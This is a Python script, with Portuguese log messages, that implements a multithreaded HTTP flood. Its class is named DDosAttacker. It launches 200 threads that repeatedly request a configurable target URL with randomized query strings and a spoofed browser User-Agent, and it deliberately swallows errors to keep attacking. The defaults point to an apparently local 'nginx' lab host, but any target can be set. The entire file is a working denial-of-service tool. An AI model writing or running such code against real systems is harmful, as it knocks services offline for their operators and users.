import requests
import threading
import time
import random
import logging
import os
import argparse

# Configuração agressiva
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

class DDosAttacker:
    def __init__(self, target_url, num_threads=200, duration=120):
        self.target_url = target_url
        self.num_threads = num_threads
        self.duration = duration
        self.stop_event = threading.Event()
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection": "keep-alive"
        })

    def worker(self):
        """Worker thread that continuously makes requests until stopped"""
        while not self.stop_event.is_set():
            try:
                rand = random.randint(1, 10**6)
                url = f"{self.target_url}?rand={rand}&attack=true"
                self.session.get(url, timeout=2)
            except Exception as e:
                # Silently ignore errors to keep attacking
                pass
            # Add small delay to prevent complete CPU lock
            time.sleep(0.01)

    def attack(self):
        logger.info(f"🔥 Iniciando ataque DDoS em {self.target_url}")
        logger.info(f"Threads: {self.num_threads} | Duração: {self.duration}s")
        
        # Start worker threads
        threads = []
        for _ in range(self.num_threads):
            t = threading.Thread(target=self.worker)
            t.daemon = True
            t.start()
            threads.append(t)
        
        # Run attack for specified duration
        start_time = time.time()
        while time.time() - start_time < self.duration:
            time.sleep(0.1)  # Check every 100ms
            
        # Signal threads to stop
        self.stop_event.set()
        logger.info("🛑 Sinalizando threads para parar")
        
        # Give threads time to exit
        time.sleep(2)
        logger.info("✅ Ataque concluído")

if __name__ == "__main__":
    # Read parameters from environment variables or use defaults
    target_host = os.getenv('TARGET_HOST', 'nginx')
    target_port = os.getenv('TARGET_PORT', '80')
    target_endpoint = os.getenv('TARGET_ENDPOINT', '/api/v1/data')
    duration = int(os.getenv('ATTACK_DURATION', '120'))
    threads = int(os.getenv('THREADS', '200'))
    
    # Parse command-line arguments (override environment variables)
    parser = argparse.ArgumentParser()
    parser.add_argument('--host', default=target_host)
    parser.add_argument('--port', default=target_port)
    parser.add_argument('--endpoint', default=target_endpoint)
    parser.add_argument('--duration', type=int, default=duration)
    parser.add_argument('--threads', type=int, default=threads)
    args = parser.parse_args()
    
    # Build full target URL
    target_url = f"http://{args.host}:{args.port}{args.endpoint}"
    
    attacker = DDosAttacker(target_url, args.threads, args.duration)
    attacker.attack()